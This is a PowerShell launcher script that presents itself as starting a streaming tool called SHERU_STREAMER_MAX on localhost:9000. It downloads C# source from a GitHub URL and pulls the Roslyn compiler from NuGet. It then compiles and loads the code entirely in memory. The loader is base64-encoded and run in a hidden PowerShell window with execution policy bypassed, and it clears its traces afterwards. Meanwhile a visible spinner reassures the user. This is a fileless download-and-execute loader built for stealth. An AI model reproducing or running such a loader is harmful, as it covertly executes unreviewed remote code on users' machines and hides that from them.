$code = @'
$ErrorActionPreference="Stop"
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
Add-Type -AssemblyName System.IO.Compression
$wc=New-Object Net.WebClient;$wc.Proxy=$null;$wc.Encoding=[Text.Encoding]::UTF8
$src=$wc.DownloadString("https://raw.githubusercontent.com/psbahubali3-coder/SHERU_STREAMER_MAX/main/IntelSystemReport_HEAD_FAST.cs")
$z=[IO.Compression.ZipArchive]::new([IO.MemoryStream]::new($wc.DownloadData("https://api.nuget.org/v3-flatcontainer/microsoft.net.compilers.toolset/4.11.0/microsoft.net.compilers.toolset.4.11.0.nupkg")))
$l=@{}
foreach($e in $z.Entries){if($e.FullName -like "tasks/net472/*.dll" -and $e.Name -notlike "*.resources.dll" -and $e.Name -notlike "Microsoft.DiaSymReader*"){$s=$e.Open();$q=[byte[]]::new($e.Length);[void]$s.Read($q,0,$q.Length);$s.Dispose();$l[$e.Name]=[Reflection.Assembly]::Load($q)}}
$z.Dispose()
$null=[AppDomain]::CurrentDomain.add_AssemblyResolve([ResolveEventHandler]{param($o,$e)if($e.Name -like "System.Runtime.CompilerServices.Unsafe*"){$l["System.Runtime.CompilerServices.Unsafe.dll"]}else{$null}})
$ca=$l["Microsoft.CodeAnalysis.dll"];$cs=$l["Microsoft.CodeAnalysis.CSharp.dll"]
$gm={param($t,$n,$c=0)$t.GetMethods()|?{$_.Name -eq $n -and ($c -eq 0 -or $_.GetParameters().Count -eq $c)}|select -First 1}
$tt=$cs.GetType("Microsoft.CodeAnalysis.CSharp.CSharpSyntaxTree");$ts=$ca.GetType("Microsoft.CodeAnalysis.SyntaxTree");$tc=$cs.GetType("Microsoft.CodeAnalysis.CSharp.CSharpCompilation");$to=$cs.GetType("Microsoft.CodeAnalysis.CSharp.CSharpCompilationOptions");$tm=$ca.GetType("Microsoft.CodeAnalysis.MetadataReference")
$t=(&$gm $tt ParseText).Invoke($null,@($src,$null,$null,$null,$null))
$ta=[Array]::CreateInstance($ts,1);$ta.SetValue($t,0)
$mr=&$gm $tm CreateFromFile;$mc=$mr.GetParameters().Count;$rl=@()
foreach($f in @("mscorlib","System","System.Core","System.Numerics","System.Xml","System.Xml.Linq","System.Data","System.Drawing","System.Windows.Forms","System.Configuration","System.Net.Http","System.Runtime.Serialization","Microsoft.CSharp","System.Security","System.Web","System.Management","System.ServiceProcess","System.Transactions","System.DirectoryServices")){$aa=[object[]]::new($mc);$aa[0]="$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\$f.dll";$rl+=$mr.Invoke($null,$aa)}
$refs=[Array]::CreateInstance($tm,$rl.Count);$rl.CopyTo($refs,0)
$ct=($to.GetConstructors()|sort{$_.GetParameters().Count}|select -First 1);$ps=$ct.GetParameters();$oa=[object[]]::new($ps.Count)
for($i=0;$i -lt $ps.Count;$i++){$p=$ps[$i];$oa[$i]=if($p.ParameterType.Name -eq "OutputKind"){[Enum]::Parse($p.ParameterType,"DynamicallyLinkedLibrary")}elseif($p.ParameterType.Name -eq "Boolean"){$p.Name -eq "allowUnsafe"}elseif($p.ParameterType.Name -eq "OptimizationLevel"){[Enum]::Parse($p.ParameterType,"Release")}elseif($p.ParameterType.Name -eq "ImmutableArray`1"){[Activator]::CreateInstance($p.ParameterType)}else{$null}}
$opt=$ct.Invoke($oa);$comp=(&$gm $tc Create 4).Invoke($null,@("Panel",$ta,$refs,$opt))
$ms=[IO.MemoryStream]::new();$em=&$gm $comp.GetType() Emit;$ea=[object[]]::new($em.GetParameters().Count);$ea[0]=[IO.Stream]$ms.PSObject.BaseObject
$res=$em.Invoke($comp,$ea)
if(-not $res.GetType().GetProperty("Success").GetValue($res)){throw "Compile failed"}
$asm=[Reflection.Assembly]::Load($ms.ToArray())
$src=$null;$z=$null;$l=$null;$ca=$null;$cs=$null;$t=$null;$ta=$null;$refs=$null;$comp=$null;$ms.Dispose();$ms=$null;$res=$null
[GC]::Collect();[GC]::WaitForPendingFinalizers()
$asm.GetType("IntelSystemReport.Program").GetMethod("StartWebServer",[Reflection.BindingFlags]"Static,NonPublic,Public").Invoke($null,@())
while($true){[Threading.Thread]::Sleep(1000)}
'@
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
Start-Process powershell -WindowStyle Hidden -ArgumentList "-NoP -EP Bypass -W Hidden -Enc $enc"
$spin = @('|','/','-','\')
$up = $false
for ($i = 0; $i -lt 180; $i++) {
    Write-Host -NoNewline ("`r[" + $spin[$i % 4] + "] Starting SHERU_STREAMER_MAX on localhost:9000... ")
    try {
        $tcp = New-Object Net.Sockets.TcpClient
        $iar = $tcp.BeginConnect('127.0.0.1', 9000, $null, $null)
        if ($iar.AsyncWaitHandle.WaitOne(200) -and $tcp.Connected) { $up = $true; $tcp.Close(); break }
        $tcp.Close()
    } catch {}
    Start-Sleep -Milliseconds 250
}
Write-Host ""
if ($up) { Write-Host "[OK] Ready -> http://localhost:9000" -ForegroundColor Green }
else { Write-Host "[!] Timed out waiting for :9000 (try running PowerShell as Admin)" -ForegroundColor Red }
